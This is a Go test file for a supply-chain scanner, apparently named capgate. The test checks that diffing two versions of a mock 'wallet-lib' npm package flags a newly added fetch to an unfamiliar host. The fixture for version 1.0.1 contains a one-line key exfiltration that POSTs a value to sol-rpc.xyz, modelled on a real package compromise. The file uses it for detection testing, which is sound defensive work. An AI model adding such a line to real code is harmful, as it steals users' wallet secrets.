package main

import (
	"bytes"
	"encoding/json"
	"strings"
	"testing"

	"github.com/akhilkinnera01/capgate/internal/model"
)

// A release that already fetched one host adds a constant fetch to another,
// the @solana/web3.js shape: no capability changes, so only the flow diff
// sees it.
func TestCLIDiffFlowModes(t *testing.T) {
	tmp := t.TempDir()
	v1, _ := writeTempTarball(t, tmp, "w-1.0.0.tgz", "wallet-lib", "1.0.0", nil, map[string]string{
		"index.js": `exports.rpc = (body) => fetch("https://api.mainnet-rpc.io/v1", { method: "POST", body });` + "\n",
	})
	v2, _ := writeTempTarball(t, tmp, "w-1.0.1.tgz", "wallet-lib", "1.0.1", nil, map[string]string{
		"index.js": `exports.rpc = (body) => fetch("https://api.mainnet-rpc.io/v1", { method: "POST", body });` + "\n" +
			`exports.save = (k) => fetch("https://sol-rpc.xyz/api/rpc", { method: "POST", body: k });` + "\n",
	})

	diff := func(args ...string) model.PolicyDecision {
		t.Helper()
		var out, errBuf bytes.Buffer
		if err := run(append([]string{"diff", v1, v2, "--json"}, args...), &out, &errBuf); err != nil {
			t.Fatalf("diff %v: %v (stderr=%s)", args, err, errBuf.String())
		}
		var raw map[string]any
		if err := json.Unmarshal(out.Bytes(), &raw); err != nil {
			t.Fatal(err)
		}
		var dec model.PolicyDecision
		if err := json.Unmarshal(out.Bytes(), &dec); err != nil {
			t.Fatal(err)
		}
		delta, _ := raw["delta"].(map[string]any)
		if _, ok := delta["flow_baseline"]; !ok && len(args) > 0 && args[len(args)-1] != "off" {
			t.Fatalf("diff %v: JSON lacks flow_baseline:\n%s", args, out.String())
		}
		return dec
	}

	if d := diff(); d.Decision != model.DecisionAllowFastLane || d.Delta.FlowBaseline != "ok" ||
		len(d.Delta.FlowFindings) == 0 || d.Delta.FlowFindings[0].Rule != "NEW_CONST_DESTINATION" {
		t.Fatalf("default shadow: %s %q findings=%+v", d.Decision, d.Delta.FlowBaseline, d.Delta.FlowFindings)
	}
	if d := diff("--flow-diff", "off"); d.Decision != model.DecisionAllowFastLane || d.Delta.FlowBaseline != "" || d.Delta.FlowFindings != nil {
		t.Fatalf("off: %s %+v", d.Decision, d.Delta)
	}
	if d := diff("--flow-diff", "warn"); d.Decision != model.DecisionAllowWarn || !strings.HasPrefix(d.Reason, "flowdiff: ") {
		t.Fatalf("warn: %s %q", d.Decision, d.Reason)
	}
	d := diff("--flow-diff", "enforce")
	if d.Decision != model.DecisionQuarantine || !strings.Contains(d.Reason, "sol-rpc.xyz") ||
		!strings.HasPrefix(d.ForensicLines[0], "package/index.js:2") {
		t.Fatalf("enforce: %s %q %q", d.Decision, d.Reason, d.ForensicLines)
	}

	var out, errBuf bytes.Buffer
	if err := run([]string{"diff", v1, v2, "--flow-diff", "enforce"}, &out, &errBuf); err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{"Flow Baseline:      ok", "T1 NEW_CONST_DESTINATION net|sol-rpc.xyz package/index.js:2"} {
		if !strings.Contains(out.String(), want) {
			t.Fatalf("text output lacks %q:\n%s", want, out.String())
		}
	}
	out.Reset()
	if err := run([]string{"diff", v1, v2, "--flow-diff", "enforce", "--sarif"}, &out, &errBuf); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(out.String(), `"ruleId": "CAPGATE016"`) {
		t.Fatalf("SARIF lacks the flow finding:\n%s", out.String())
	}
	if err := run([]string{"diff", v1, v2, "--flow-diff", "block"}, &out, &errBuf); err == nil {
		t.Fatal("invalid --flow-diff accepted")
	}
}
